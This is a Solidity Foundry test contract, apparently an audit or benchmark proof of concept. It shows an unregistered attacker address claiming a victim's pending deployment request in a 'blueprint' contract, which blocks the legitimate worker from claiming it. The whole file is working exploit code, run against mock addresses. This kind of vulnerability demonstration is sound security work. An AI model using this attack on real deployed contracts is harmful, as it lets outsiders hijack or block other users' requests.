// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L02_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);

        _registerWorker();

        bytes32 pid1 = bytes32(uint256(0x1111));
        bytes32 req1 = _createDeploymentRequest(VICTIM, pid1, "proposal-one");

        vm.prank(workerAddress);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legitimate worker could not claim before attack");

        bytes32 pid2 = bytes32(uint256(0x2222));
        _createDeploymentRequest(VICTIM, pid2, "proposal-two");

        bytes32 recoveredPid = blueprint.getLatestUserProjectID(VICTIM);
        bytes32 recoveredReq = blueprint.getLatestDeploymentRequestID(VICTIM);
        assertEq(recoveredPid, pid2, "latest project id mismatch");
        assertEq(blueprint.getWorkerPublicKey(ATTACKER).length, 0, "attacker should be unregistered");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(recoveredPid, recoveredReq);

        vm.prank(workerAddress);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", recoveredPid, recoveredReq)
        );
        assertFalse(okAfter, "operation still works");
    }

    function _registerWorker() private {
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(bytes("worker-public-key"));
        assertGt(blueprint.getWorkerPublicKey(workerAddress).length, 0, "worker not registered");
    }

    function _createDeploymentRequest(address user, bytes32 pid, string memory proposal) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "https://app.crestal.network");
    }
}
